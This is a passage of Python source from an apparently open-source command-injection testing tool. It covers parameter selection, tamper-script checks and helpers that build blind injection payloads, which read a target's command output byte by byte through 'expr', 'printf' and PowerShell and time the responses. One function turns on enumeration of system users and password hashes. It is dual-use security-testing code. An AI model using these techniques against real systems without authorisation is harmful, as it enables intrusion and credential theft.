  for is the most that can be required of it, whichever of the two is the smaller.
  """
  if timesec:
    relative = min(relative, timesec * settings.MIN_RELATIVE_DELAY_MARGIN)
  margin = max(settings.TIME_STDEV_COEFF * deviation, relative)
  return max(settings.MIN_VALID_DELAYED_RESPONSE, mean + margin)

# How late an answer has to be before it counts as a delay that was asked for.
def current_delay_threshold(timesec=None):
  # Turned off with '--disable-stats': the delay asked for is then the only thing a probe is read
  # against, which is what the caller falls back to where no threshold is returned.
  if menu.options.disable_stats:
    return None
  # The payload costs more than a plain request - on the file-based path, two PowerShell launches
  # more - so what it costs with nothing held back is the only thing a probe can be judged against.
  # The plain model answers only until enough probes have been seen to have one of their own; the
  # two are never pooled, since a spread that wide reads as deviation and lifts the threshold above
  # the delay it exists to catch.
  if len(settings.PROBE_RESPONSE_TIMES) >= settings.MIN_PROBE_RESPONSES:
    probe_threshold = _delay_threshold_from(settings.PROBE_RESPONSE_TIMES, timesec)
    if probe_threshold is not None:
      return probe_threshold
  return _delay_threshold_from(settings.RESPONSE_TIMES, timesec)

"""
Time related shell condition. Uses the adaptive threshold once available, else a fixed one.
"""
def time_related_shell(exec_time, timesec):
  # Given up on without an answer ('--ignore-timeouts') is not evidence either way.
  if exec_time is None:
    return False
  if settings.BASELINE_TARGET:
    warm_up_response_baseline(*settings.BASELINE_TARGET)
  lower_limit = current_delay_threshold(timesec)
  delayed = exec_time >= lower_limit if lower_limit is not None else exec_time >= timesec

  return delayed

"""
Message regarding time related attcks
"""
def time_related_attaks_msg():
  if not settings.TIME_RELATED_ATTACK_WARNING:
    warn_msg = "Excessive network load may affect the reliability of time-related payloads."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  settings.TIME_RELATED_ATTACK_WARNING = True

"""
Check if defined "--url-reload" option.
"""
def reload_url_msg(technique):
  warn_msg = "On the " + short_technique_label(technique) + ", the '--url-reload' switch is not available."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Decision if the user-defined HTTP authenticatiob type,
is different than the one identified by heuristics.
"""
def identified_http_auth_type(auth_type):
  warn_msg = "Identified different HTTP authentication type ("
  warn_msg += auth_type.lower() + ") than that you have provided ("
  warn_msg += menu.options.auth_type + ")."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  message = "How do you want to proceed? [(C)ontinue/(s)kip] "
  while True:
    proceed_option = (common.read_input(message, default="C", check_batch=True) or "C").strip().lower()
    if proceed_option in ("c", "s", "q"):
      break
    common.invalid_option(proceed_option)
  if proceed_option == "s":
    return False
  elif proceed_option == "c":
    return True
  elif proceed_option == "q":
    raise SystemExit()

"""
Retrieve everything from the supported enumeration options.
"""
def enable_all_enumeration_options():
  # Retrieve current user name.
  menu.options.current_user = True
  # Retrieve current hostname.
  menu.options.hostname = True
  # Retrieve system information.
  menu.options.sys_info = True
  if settings.TARGET_OS == settings.OS.WINDOWS:
    # Check if the current user have admin privileges.
    menu.options.is_admin = True
    # Retrieve PowerShell's version number.
    menu.options.ps_version = True
  else:
    # Check if the current user have root privileges.
    menu.options.is_root = True
  # Retrieve system users.
  menu.options.users = True
  # Retrieve system users privileges.
  menu.options.privileges = True
  # Retrieve system users password hashes.
  menu.options.passwords = True

"""
The items of a list option, split on any of its separators and stripped.
"""
def option_list(raw):
  return [_.strip() for _ in re.split(settings.OPTION_LIST_SPLITTING_REGEX, raw or "") if _.strip()]

"""
The parameter names given as a list, split the way the option accepts them.
"""
def parse_parameter_list(raw):
  if raw.startswith("="):
    raw = raw[1:]
  return [p.split("=")[0] if "=" in p else p for p in option_list(raw)]

# Whether a parameter is one of the given names, compared as written and URL-decoded.
def parameter_named(name, names):
  return name in names or _urllib.parse.unquote(name) in [_urllib.parse.unquote(_) for _ in names]

# An XML attribute place ('element@attribute') is also named by its bare attribute name; no other place is matched by a part of its name.
def place_named(name, names, xml_attribute=False):
  return parameter_named(name, names) or (xml_attribute and "@" in name and parameter_named(name.rsplit("@", 1)[1], names))

"""
Parse -p/--skip into their own lists.
"""
def check_provided_parameters():

  if menu.options.test_parameter:
    settings.TESTABLE_PARAMETERS_LIST = parse_parameter_list(menu.options.test_parameter)

  if menu.options.skip_parameter:
    settings.SKIP_PARAMETERS_LIST = parse_parameter_list(menu.options.skip_parameter)

  if menu.options.test_parameter and menu.options.skip_parameter:
    if any(parameter_named(_, settings.SKIP_PARAMETERS_LIST) for _ in settings.TESTABLE_PARAMETERS_LIST) or \
       any(header_named(_, settings.TESTABLE_PARAMETERS_LIST) and header_named(_, settings.SKIP_PARAMETERS_LIST) for _ in settings.HTTP_HEADER_ALIASES):
      err_msg = "The options '-p' and '--skip' cannot be used "
      err_msg += "simultaneously for the same parameter(s)."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)

  # A plain list of names is accepted in place of an expression, and becomes one that matches those
  # names whole - so '--param-exclude="id,ses"' does not also exclude 'session_id'.
  if menu.options.param_exclude:
    if re.search(r"\A\w+,", menu.options.param_exclude):
      menu.options.param_exclude = r"\A(" + "|".join(re.escape(_.strip()) for _ in menu.options.param_exclude.split(settings.PARAMETER_SPLITTING_REGEX)) + r")\Z"
    try:
      re.compile(menu.options.param_exclude)
    except Exception as err:
      err_msg = "Invalid regular expression '" + menu.options.param_exclude + "' (" + str(err) + ")."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)

  if menu.options.param_filter:
    settings.PARAM_FILTER_PLACES = [_.strip() for _ in menu.options.param_filter.upper().split(settings.PARAMETER_SPLITTING_REGEX) if _.strip()]

  if menu.options.randomize:
    # Given as 'name=v1,v2;name2=...', each name is drawn from the values listed for it.
    if all(_ in menu.options.randomize for _ in ("=", ",")):
      settings.RANDOMIZE_PARAMETERS_LIST = []
      for part in menu.options.randomize.split(";"):
        name, separator, values = part.partition("=")
        if not name.strip():
          continue
        settings.RANDOMIZE_PARAMETERS_LIST.append(name.strip())
        if separator:
          settings.RANDOM_POOL[name.strip()] = tuple(_.strip() for _ in values.split(",") if _.strip())
    else:
      settings.RANDOMIZE_PARAMETERS_LIST = parse_parameter_list(menu.options.randomize)
    # A parameter cannot be both the one carrying a new value every request and the one a payload
    # is placed in - the next request would rewrite the payload.
    clash = [_ for _ in settings.RANDOMIZE_PARAMETERS_LIST if parameter_named(_, settings.TESTABLE_PARAMETERS_LIST)]
    if clash:
      err_msg = "The option '--randomize' is incompatible with the option '-p', for the parameter"
      err_msg += "s"[len(clash) == 1:] + " '" + ", ".join(clash) + "'."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)


"""
-p is an exclusive allowlist, --skip a blocklist, neither given tests everything.
"""
"""
Whether a parameter has already been tested, in the place it is carried in.
"""
def already_tested(place, check_parameter):
  return tested_parameter_name(place, check_parameter) in settings.TESTED_PARAMETERS_LIST

"""
What a parameter is remembered as - the place it is carried in and its name, so that the same name
in two places is two parameters. Written and read through here, or the two drift apart.
"""
def tested_parameter_name(place, check_parameter):
  return str(place) + ":" + str(check_parameter)

"""
Whether any of the given names asks for the header, under any of the names that header answers to.
"""
def header_named(header, names):
  if not names:
    return False
  if isinstance(names, str):
    names = [names]
  wanted = [str(_).lower() for _ in names]
  return any(alias in wanted for alias in settings.HTTP_HEADER_ALIASES.get(header, (header.lower(),)))

"""
Whether any standard header was asked for by name.
"""
def any_header_named(names):
  return any(header_named(header, names) for header in settings.HTTP_HEADER_ALIASES)

# A header place as named, lowercased and with a standard header's alias read as its name ('ua#2' is 'user-agent#2').
def header_alias_point(name):
  name = name.lower()
  base, point = re.match(r"(.*?)(#\d+)?\Z", name).groups()
  for header, aliases in settings.HTTP_HEADER_ALIASES.items():
    if base in aliases:
      return header.lower() + (point or "")
  return name

# Whether '-p' names another place a marker sets in the same value or path ('a#2'), and not this one; a header's in any case.
def another_point_named(name, ignore_case=False):
  named = parse_parameter_list(menu.options.test_parameter) if menu.options.test_parameter else []
  if ignore_case:
    name, named = name.lower(), [header_alias_point(_) for _ in named]
  point = re.search(r"#\d+\Z", name)
  return bool(point) and not parameter_named(name, named) and any(re.match(re.escape(name[:point.start()]) + r"#\d+\Z", _) for _ in named)

# Whether '--skip' names this place, marked or not, and '-p' does not name it too; a header's in any case.
def point_skipped(name, ignore_case=False):
  named = parse_parameter_list(menu.options.test_parameter) if menu.options.test_parameter else []
  skipped = list(settings.SKIP_PARAMETERS_LIST)
  if ignore_case:
    name, named, skipped = name.lower(), [header_alias_point(_) for _ in named], [header_alias_point(_) for _ in skipped]
  # A name given bare leaves out every place of its value, as '-p' with that name tests them all.
  return (parameter_named(name, skipped) or parameter_named(re.sub(r"#\d+\Z", "", name), skipped)) and not parameter_named(name, named)

# Whether this parameter is one the run was told to test.
def is_parameter_testable(name, xml_attribute=False):
  if settings.TESTABLE_PARAMETERS_LIST:
    return place_named(name, settings.TESTABLE_PARAMETERS_LIST, xml_attribute)
  if settings.SKIP_PARAMETERS_LIST:
    return not place_named(name, settings.SKIP_PARAMETERS_LIST, xml_attribute)
  return True

"""
Why nothing was tested, which happens for two reasons that read nothing alike.

One is a name given with '-p' that the request does not carry - what was asked for is not there.
The other is every parameter it does carry having been set aside, by '--skip', '--param-exclude',
'--randomize' or '--smart' - what was asked for is there, and was deliberately left alone. Told the
first while looking at the parameter in their own URL, the user is sent after something that is not
wrong; which option set it aside is already said, parameter by parameter, further up.
"""
def nothing_tested_message():
  if settings.TESTABLE_PARAMETERS_LIST and not settings.TESTABLE_PARAMETERS:
    return "All testable parameters you provided are not present within the given request data."
  return "No parameter was left to test: every one the request carries was set aside."

"""
Identify and print non-listed/skipped parameters that were provided but not part of the request.
"""
def testable_parameters(url, check_parameters, xml_attributes=False):
  if settings.SKIP_PARAMETERS_LIST:
    skipped = [p for p in check_parameters if place_named(p, settings.SKIP_PARAMETERS_LIST, xml_attributes)]
    if skipped:
      info_msg = "Skipping " + check_http_method(url) + " parameter" + ('', 's')[len(skipped) > 1] + " '" + ", ".join(skipped) + "'."
      settings.print_data_to_stdout(settings.print_info_msg(info_msg))

  if settings.TESTABLE_PARAMETERS_LIST:
    settings.TESTABLE_PARAMETERS = bool(
      settings.TESTABLE_PARAMETERS or
      any(place_named(p, settings.TESTABLE_PARAMETERS_LIST, xml_attributes) for p in check_parameters)
    )

    # A place a marker set is one the request carries, whichever pass tests it, and a value's places ('a#1') are that value ('a').
    carried = list(check_parameters) + settings.CUSTOM_INJECTION_MARKER_PARAMETERS_LIST
    carried = carried + [re.sub(r"#\d+\Z", "", _) for _ in carried]
    # And an XML attribute place ('element@attribute') is its bare attribute name too.
    if xml_attributes:
      carried = carried + [_.rsplit("@", 1)[1] for _ in check_parameters if "@" in _]
    non_listed_params = [p for p in settings.TESTABLE_PARAMETERS_LIST if not any(parameter_named(_, [p]) for _ in carried)]
    if non_listed_params:
      http_method = check_http_method(url)
      if http_method not in settings.METHODS_WITH_NON_LISTED_PARAMS:
        settings.METHODS_WITH_NON_LISTED_PARAMS.append(http_method)
        warn_msg = "Provided parameter" + ("s" if len(non_listed_params) != 1 else "") + " '"
        warn_msg += ", ".join(non_listed_params) + "'" + (" are", " is")[len(non_listed_params) == 1]
        warn_msg += " not inside the " + http_method + "."
        settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
The one sentence a tamper script is listed by, read off its own 'About:'.

However many lines that sentence was written over: read as the first line alone, a description long
enough to wrap was listed cut off, which reads as a truncated answer from commix rather than as a
description that is merely long. The block itself ends where the next key does, or where the
docstring does - a script whose 'About:' is the only key it carries has nothing but the latter. The
lines a script adds under its opening sentence, a bullet apiece for the target families it treats
differently, elaborate rather than continue it, and belong to neither.
"""
def tamper_description(content):
  match = re.search(r'About:(.*?)(?=\n[A-Z][A-Za-z]*:|\n""")', content, re.S)
  if not match:
    return ""
  description = ""
  for line in match.group(1).split(settings.END_LINE.LF):
    line = line.strip()
    # A bullet is the marker and then a space; '->' and '-An' are a sentence carrying on.
    if not line or line.split(settings.SINGLE_WHITESPACE)[0] in ("*", "-"):
      break
    description = (description + settings.SINGLE_WHITESPACE + line).strip()
    if description.endswith("."):
      break
  return description[0].upper() + description[1:] if description else description

"""
Lists available tamper scripts
"""
def list_tamper_scripts():
  info_msg = "Listing available tamper scripts."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  
  if menu.options.list_tampers:
    message = ""

    # Sorted by the name each one is listed and asked for by, not by the path it happens to sit at -
    # which is the category directory, and groups the listing by something the reader is not looking
    # a script up by.
    for _, script in sorted(tamper_script_paths().items()):
      with open(script, "rb") as script_file:
        content = script_file.read().decode(settings.DEFAULT_CODEC)
      comment = tamper_description(content)
      if comment:
        script_name = os.path.basename(script)
        message += (
          "* "
          + Fore.LIGHTYELLOW_EX
          + script_name
          + Style.RESET_ALL
          + " - "
          + comment
          + "\n"
        )

    settings.print_data_to_stdout(message.rstrip())
    
"""
Shared building blocks for tamper scripts' own dependencies() checks - each script decides which
of these apply to it, instead of a central list here trying to track every script's constraints.
"""
"""
Both of these test the operating system, because that is what commix knows - but what they are
really enforcing is the syntax a script is written in, so that is what they say. A shell is named
rather than the host it usually comes with.
"""
def tamper_dep_windows_only(tamper_name):
  if settings.TARGET_OS != settings.OS.WINDOWS:
    return "The '" + tamper_name + ".py' tamper script needs 'cmd.exe'. Skipping tamper script."

# Why this script cannot be applied to a Windows target.
"""
Said once where a script writes what only some shells read.

A brace expansion is read by 'bash' and 'ksh' and by no POSIX shell that is neither; ANSI-C quoting
is read by those and 'zsh'. Which shell answers at the other end is not something a run is told, and
a target running another answers such a payload exactly as it answers a parameter that was never
injectable - so it is said rather than refused, the choice being the one running it to make.
"""
def tamper_shell_note(tamper_name, shells):
  named = ["'" + shell + "'" for shell in shells]
  warn_msg = "The '" + tamper_name + ".py' tamper script is only read by a "
  warn_msg += (", ".join(named[:-1]) + " or " + named[-1]) if len(named) > 1 else named[0]
  warn_msg += " shell, so another answers its payloads as not injectable."
  settings.print_once(warn_msg)

def tamper_dep_unix_only(tamper_name):
  if settings.TARGET_OS == settings.OS.WINDOWS:
    return "The '" + tamper_name + ".py' tamper script needs a POSIX shell. Skipping tamper script."

def tamper_dep_command_incompatible(tamper_name):
  """
  Why this script cannot be applied where the payload is a command rather than evaluated code.

  The mirror of 'tamper_dep_eval_incompatible': what these scripts rewrite is the syntax of the
  language doing the evaluating, which a payload going straight to a shell never carries.

  'menu.options.eval_sink' alone misses the heuristic probe 'code_injections_heuristic_basic' sends
  before that option is ever set - it already carries eval syntax, not a command, which is what
  'EVAL_BASED_STATE' marks regardless of whether '--eval' was given.
  """
  if not menu.options.eval_sink and not settings.EVAL_BASED_STATE:
    return "The '" + tamper_name + ".py' tamper script needs code injection (i.e. '--eval'). Skipping tamper script."

# Why this script cannot be applied to an evaluated language other than the one it is written for.
def tamper_dep_grammar_only(tamper_name, language):
  if settings.EVAL_GRAMMAR.NAME != language:
    return "The '" + tamper_name + ".py' tamper script needs '" + language + "' code injection. Skipping tamper script."

def tamper_dep_eval_incompatible(tamper_name):
  """
  What these scripts cannot survive is the sink, not the technique that reaches it.

  Asked of the classic technique alone, they were skipped there and applied everywhere else - and
  code injection is now proven time-based and file-based as well, so the payloads they would have
  corrupted were being sent by every technique but the one that refused them.

  'menu.options.eval_sink' alone misses the heuristic probe 'code_injections_heuristic_basic' sends
  before that option is ever set - a shell-only rewrite applied to that probe's own eval syntax
  corrupts it into something no language reads back the way the probe needs, which is what
  'EVAL_BASED_STATE' catches regardless of whether '--eval' was given yet.
  """
  if menu.options.eval_sink or settings.EVAL_BASED_STATE:
    return "Code injection (i.e. '--eval') does not support the usage of '" + tamper_name + ".py'. Skipping tamper script."

# Why this script cannot be applied where no time-related technique is in scope.
def tamper_dep_time_related_only(tamper_name):
  time_related_in_scope = len(menu.options.tech) == 0 or "t" in menu.options.tech or "f" in menu.options.tech
  if not time_related_in_scope:
    return "Only time-related techniques support the usage of '" + tamper_name + ".py'."

# Why this script cannot be applied alongside an interpreter of the user's own.
def tamper_dep_interpreter_incompatible(tamper_name):
  if menu.options.interpreter:
    return "Option '--interpreter' does not support the usage of '" + tamper_name + ".py'. Skipping tamper script."

"""
What separates the payload's words at this point in the run.

The list is shared and the scripts that substitute whitespace rewrite it as they go, so one of them
undoing its own entry can leave it empty - and a script reading the first entry outright then
raises, which is turned into a critical error and ends the run. Where there is nothing in it, a
plain space is what the payload was built with in the first place.
"""
def current_whitespace():
  return settings.WHITESPACES[0] if len(settings.WHITESPACES) != 0 else settings.SINGLE_WHITESPACE

# The separator the parameter at hand was proved on, for a rewrite choosing between forms by it.
"""
Where the command the run was asked to execute sits in the payload it is being looked for in.

Looked for the way it is written there rather than the way it was typed: a gap inside it may be
spelled by whatever this run spells one with by the time a script is handed the payload, and a
script that asks for the literal text finds nothing - which once sent it back to the payload the run
started with, throwing away the work of every script before it.
"""
def command_in(payload):
  if not settings.USER_APPLIED_CMD:
    return None
  return re.search(blank_tolerant(applied_cmd(payload)), payload)

"""
A byte written into a payload as the character it is, or nothing where it cannot be.

A comparison that names the character rather than its ordinal needs the character spelled out, and
only a printable one can be: a control byte written raw is one more thing for the transport and the
target's own decoding to agree about, and a NUL cannot be in an argument at all. The four a double
quoted string reads as syntax are escaped; the rest stand as they are.
"""
def byte_literal(ordinal):
  if ordinal < 32 or ordinal > 126:
    return None
  character = chr(ordinal)
  return ("\\" + character) if character in '"\\$`' else character

# Whether a byte's ordinal can be read at all, which is what 'printf' is there for: where the run
# has traded it away, a comparison names the character instead and only a printable one can be named.
def ordinal_unavailable():
  return settings.PRINT_WITH_ECHO and settings.TARGET_OS != settings.OS.WINDOWS

"""
Whether the byte at this position is one of a set of characters, asked as a single match.

Where a boundary keeps no variable to hold the output, the reading has to be one expression - and
one that names no printer, opens no pipe and writes no '-': 'expr' answers how far a match ran, so
a match that skips to the byte and then asks for a set answers with the position where the byte is
one of them and with nothing where it is not. The set is written out character by character rather
than as a range, a range being spelled with the one character a filtered '-' takes away; ']' goes
first, where it closes nothing, and '^' is never first.
"""
def byte_in_class(byte_expression, position, ordinals):
  ordinals = [one for one in ordinals if one != ord("^") and not (dashless() and one == ord("-"))]
  members = [byte_literal(ordinal) for ordinal in sorted(ordinals)]
  if not members or None in members:
    return None, None
  # ']' closes nothing where it comes first, and '^' and '-' stand for themselves where they come
  # last - a '-' between two members would read as the range from one to the other.
  trailing = [member for member in members if member in ("^", "-")]
  written = [member for member in members if member not in ("]", "^", "-")]
  spelled = ("]" if "]" in members else "") + "".join(written) + "".join(sorted(trailing, reverse=True))
  matched = (settings.CMD_SUB_PREFIX + settings.BYTE_LOCALE + " expr \"A" + byte_expression +
             "\" : \"." + "\\{" + str(position) + "\\}[" + spelled + "]\"" + settings.CMD_SUB_SUFFIX)
  return matched, str(position + 1)

"""
The character at this position compared against the one an ordinal would have named.

'expr' answers which of two strings sorts first, and under the byte locale that is which byte comes
first - the same question the ordinal was converted for, asked without converting anything. Both
sides carry the same letter in front: one that is an operator of 'expr's own would be read as one,
and a letter shared by both leaves the ordering of what follows it untouched.
"""
def byte_collation(byte_expression, ordinal, operator, tail=""):
  literal = byte_literal(ordinal)
  if literal is None:
    return None
  # Whatever the reading appends to the byte is appended here too: a tail on one side only sorts
  # after the bare character, which would answer an equality with a no that is not the byte's.
  literal += tail
  spelled = {"-le": "<=", "-ge": ">=", "-lt": "<", "-gt": ">", "-eq": "=", "-ne": "!="}[operator]
  return (settings.CMD_SUB_PREFIX + settings.BYTE_LOCALE + " expr \"A" + literal + "\" '" + spelled +
          "' \"A" + byte_expression + "\"" + settings.CMD_SUB_SUFFIX)

# Whether the run reads a filtered '-' out of its payloads, which is what the dashless script is for.
def dashless():
  return settings.DASHLESS_TAMPER in settings.MULTI_ENCODED_PAYLOAD and settings.TARGET_OS != settings.OS.WINDOWS

def current_separator():
  boundary = settings.CONFIRMED_BOUNDARY.get(settings.CHECKING_PARAMETER)
  return boundary[2] if boundary else None

# The statements of an awk program that reads its arguments back from the end, bar the one that
# prints the result. Every loop is a 'while': a 'for' header carries two ';' of its own, which no
# newline between statements would take back. Each word is reversed and the words put back in
# reverse order too, so a command and its arguments come out the way they went in - with 'OFS'
# standing in for the space between them, a literal one being the whitespace substitution's to take.
_AWK_REVERSE_STATEMENTS = ("BEGIN{j=ARGC-1", "while(j>0){i=length(ARGV[j])",
                           "while(i>0){o=(o)(substr(ARGV[j],i,1))", "i--}",
                           "if(j>1)o=(o)(OFS)", "j--}")

def decoded_byte_output(value):
  """
  Output that was read a byte at a time, given back as the text the target printed.

  Each byte arrives as a character of its own ordinal, which is a single-byte reading - so a target
  speaking UTF-8 hands back the two characters its one accented character is written with. Reading
  those bytes as UTF-8 returns the character. Nothing else is: text that was never UTF-8 does not
  survive the round trip, and is handed back exactly as it came.

  >>> decoded_byte_output("caf\xc3\xa9")
  'caf\xe9'
  >>> decoded_byte_output("plain ascii")
  'plain ascii'
  >>> decoded_byte_output("caf\xe9")
  'caf\xe9'
  """
  try:
    raw = value.encode("latin-1")
  except (UnicodeEncodeError, AttributeError):
    return value
  # A sequence left whole is still read as its character; a byte that is not stays as it came.
  decoded = re.sub(u"[\udc80-\udcff]", lambda match: chr(ord(match.group(0)) - 0xdc00), raw.decode("utf-8", "surrogateescape"))
  return decoded if decoded != value else value

def char_pool_expands():
  """
  Whether a byte found to sit above the pool is then looked for in the rest of the range.

  The pool the search runs over is the printable characters, which is what output is made of - a
  byte above it is reached by asking for more, and that is worth the questions while the pool is
  commix's own. A pool the user wrote out is a statement about this output: a byte outside it is
  outside what was asked for, and is left unresolved rather than searched for at a cost the user
  did not ask to pay.
  """
  return not menu.options.charset and not ordinal_unavailable()

def substitution_nests():
  """
  Whether a command substitution can hold another one.

  '$( )' can; backticks cannot, not without escaping every inner pair, which is a quote more than
  the payload is proving. The separators that chain on nothing - '&' and '&&' - say what the others
  say with two commands by putting one substitution inside another, so they are only written where
  the substitution in use allows it.

  Read off the substitution itself rather than kept alongside it: the two would otherwise be two
  answers to one question, and a run that set only one of them would skip the nesting form while
  still writing '$( )', which nests perfectly well.

  >>> substitution_nests()
  True
  """
  return settings.CMD_SUB_PREFIX != settings.BACKTICK_SUBSTITUTION

# What opens a substitution around a command: a bracket of the command's own is kept apart, since '$((' opens arithmetic.
def substitution_opening(cmd):
  if settings.CMD_SUB_PREFIX.endswith("(") and cmd.startswith("("):
    return settings.CMD_SUB_PREFIX + settings.SINGLE_WHITESPACE
  return settings.CMD_SUB_PREFIX

# A command as it is written between backticks, where the shell takes one backslash of every pair off before it runs it.
def backtick_text(cmd):
  return cmd.replace("\\", "\\\\").replace("`", "\\`")

# What opens a substitution and the command in it, written so the command that runs is the one that was given.
def substituted_cmd(cmd):
  return substitution_opening(cmd) + (backtick_text(cmd) if using_backticks() else cmd)

# The command the run was asked to execute, as it is written in this payload.
def applied_cmd(payload):
  written = backtick_text(settings.USER_APPLIED_CMD)
  if using_backticks() and re.search(blank_tolerant(written), payload):
    return written
  return settings.USER_APPLIED_CMD

def uncommented_cmd(cmd):
  """
  A command without the comment it ends in, which would hide what a payload writes behind it.
  One whose quotes, brackets or expansions leave any doubt is handed back as it came.

  >>> [uncommented_cmd(cmd) for cmd in ("id # x", "id; pwd #x", "id;#x", "echo 'a # b' # c")]
  ['id', 'id; pwd', 'id;', "echo 'a # b'"]
  >>> [uncommented_cmd(cmd) for cmd in ("echo 'a # b'", "echo a#b", "echo a\\\\ # b", "echo ${x/ #/}", "# x", "echo $(id # x)")]
  ["echo 'a # b'", 'echo a#b', 'echo a\\\\ # b', 'echo ${x/ #/}', '# x', 'echo $(id # x)']
  """
  if settings.TARGET_OS == settings.OS.WINDOWS or "#" not in cmd or settings.END_LINE.LF in cmd:
    return cmd
  depth, quote, position, escaped = 0, "", 0, False
  while position < len(cmd):
    char, before = cmd[position], cmd[position - 1:position]
    if char == "\\" and quote != "'":
      position, escaped = position + 2, True
      continue
    if quote:
      # A substitution inside double quotes opens quotes of its own, and '$'...'' reads escapes.
      if quote == "\"" and (char == "`" or cmd[position:position + 2] == "$("):
        return cmd
      quote = "" if char == quote else quote
    elif char == "$" and cmd[position + 1:position + 2] in ("'", "{"):
      return cmd
    elif char in ("'", "\"", "`"):
      quote = char
    elif char == "#" and depth == 0 and not escaped and before in tuple(" \t;&|"):
      kept = cmd[:position]
      return (kept if re.search(r"\\\s+$", kept) else kept.rstrip()) or cmd
    elif char in ("(", ")"):
      depth += 1 if char == "(" else -1
    position, escaped = position + 1, False
  return cmd

def has_several_parts(cmd):
  """
  Whether a command is several, one after the other, so that a redirection behind it takes the output
  of the last one alone. What is quoted, bracketed or carried down a pipe is not a part of its own,
  and a command whose end cannot be told, or that ends in a comment, is left as it is.

  >>> [has_several_parts(cmd) for cmd in ("id; pwd", "id && pwd", "id || pwd", "id & pwd", "id;")]
  [True, True, True, True, True]
  >>> [has_several_parts(cmd) for cmd in ("id", "id | wc", "echo 'a;b'", 'echo "a;b"', "(id; pwd)", "id 2>&1", "id &>x")]
  [False, False, False, False, False, False, False]
  >>> [has_several_parts(cmd) for cmd in ("id; pwd #x", "echo 'a; id", "id; echo $(", "echo a\\\\;b", "id; echo a#b")]
  [False, False, False, False, True]
  """
  # The line a here-document ends on takes nothing behind it.
  if "<<" in cmd:
    return False
  several, depth, quote, position = False, 0, "", 0
  while position < len(cmd):
    char, before = cmd[position], cmd[position - 1:position]
    if char == "\\" and quote != "'":
      position += 2
      continue
    if quote:
      quote = "" if char == quote else quote
    elif char in ("'", "\"", "`"):
      quote = char
    elif char == "#" and (not before or before in " \t\n;&|()"):
      return False
    elif char == "(":
      depth += 1
    elif char == ")":
      depth -= 1
      if depth < 0:
        return False
    elif depth == 0 and (char in (";", settings.END_LINE.LF) or cmd[position:position + 2] == "||"):
      several = True
    elif depth == 0 and char == "&" and before not in (">", "<") and cmd[position + 1:position + 2] != ">":
      several = True
    position += 1
  return several and not quote and depth == 0

# The command as a redirection is put behind it: in brackets where it is several, so the output of each one is written.
def redirected_cmd(cmd):
  settings.FILE_BASED_GROUPED = settings.FILE_BASED_GROUPING and has_several_parts(cmd)
  return "(" + cmd + ")" if settings.FILE_BASED_GROUPED else cmd

def using_backticks():
  """
  Whether the substitution in use is the backtick one - the same question substitution_nests()
  asks, put the way the callers that escape or strip a substitution need to hear it.

  >>> using_backticks()
  False
  """
  return not substitution_nests()

def windows_output_text(cmd):
  """
  A command's output as one line, with the whitespace the shell ends it on taken off.

  Trimmed at the end alone: '.trim()' takes the leading whitespace with it, which is the output's
  own and is kept everywhere else - a POSIX payload removes a single trailing space and no more.

  >>> windows_output_text("ver").endswith(".TrimEnd()")
  True
  >>> ".trim()" in windows_output_text("ver")
  False
  """
  return "([string](cmd /c " + cmd + ")).TrimEnd()"

def windows_output_bytes(text):
  """
  The bytes a PowerShell string is written in, which is what every ordinal a search asks about is.

  '[char]' answers the code point instead, and the pool a byte is searched in stops at 255 - so a
  character past Latin-1 reads as one no byte can be, and the position is thrown away as if the
  target had answered late to everything.

  >>> windows_output_bytes("$x").startswith("([Text.Encoding]::UTF8.GetBytes(")
  True
  """
  return "([Text.Encoding]::UTF8.GetBytes(" + text + "))"

def byte_ordinal(byte_expression):
  """
  The ordinal of a single byte, as a number the search can rely on being between 0 and 255.

  A byte comes back through 'printf', which hands it over as a plain char - signed on most builds,
  so bash answers -61 for the same byte dash answers 195 for. Either answer lands back in range
  once the span is added on, and the one that was already right is left where it is.

  >>> byte_ordinal("${X}").startswith("$((")
  True
  >>> "256" in byte_ordinal("${X}")
  True
  >>> "|" in byte_ordinal("${X}")
  False
  """
  prefix, suffix = byte_ordinal_bounds()
  return prefix + byte_expression + suffix

def byte_ordinal_term(byte_expression):
  """
  The same reading, written to go inside an arithmetic expansion that is already open.

  An arithmetic expansion holding another one is not parsed alike everywhere - a dash of the age
  shipped with older distributions stops at the first '))' and calls the rest a syntax error, which
  a payload cannot be told apart from a target that simply did not answer. Opened once and the
  reading put in as a term of it, there is nothing nested to disagree over.

  >>> byte_ordinal_term("${X}").startswith("(")
  True
  >>> "$((" in byte_ordinal_term("${X}")
  False
  """
  prefix, suffix = byte_ordinal_bounds()
  # The bounds, less the expansion they open and close - what is left is the term itself, with the
  # padding that only ever sat either side of it taken off too.
  opened = prefix[len("$(("):].lstrip()
  closed = suffix[:-len("))")].rstrip()
  return opened + byte_expression + closed

def byte_ordinal_bounds():
  """
  What byte_ordinal() writes around a byte, for a rewrite that has to find the reading again and
  put its own in place of it - taken from here rather than spelled out twice and left to drift.

  >>> "".join(byte_ordinal_bounds()) in byte_ordinal("")
  True
  """
  span = str(settings.HIGHEST_BYTE + 1)
  return ("$(( ( $(" + settings.BYTE_LOCALE + " printf '%d' \"'",
          "\") + " + span + " ) % " + span + " ))")

"""
Whether a byte's ordinal can be read off 'od' as well, which takes no quote and no '%'.
"""
def ordinal_readable_through_od(interpreter=None):
  return settings.TARGET_OS != settings.OS.WINDOWS and not interpreter and not menu.options.eval_sink and \
         not ordinal_unavailable() and not dashless()

"""
Settle which way a byte's ordinal is read on this target, 'asks' answering whether a command's first byte
is the one it is given. True where the reading in use was changed for the other one.
"""
def ordinal_reading_changed(asks):
  command, expected = settings.PIPE_RETRIEVAL_PROBE
  if asks(command, ord(expected)):
    return False
  settings.ORDINAL_THROUGH_OD = not settings.ORDINAL_THROUGH_OD
  if asks(command, ord(expected)):
    return True
  settings.ORDINAL_THROUGH_OD = not settings.ORDINAL_THROUGH_OD
  return False

# A byte no output is likely to begin with, which is what a reading the target took a character out of answers.
def ordinal_in_doubt(ordinal):
  return ordinal is None or ordinal < ord("\n")

def awk_separator_usable(separator):
  """
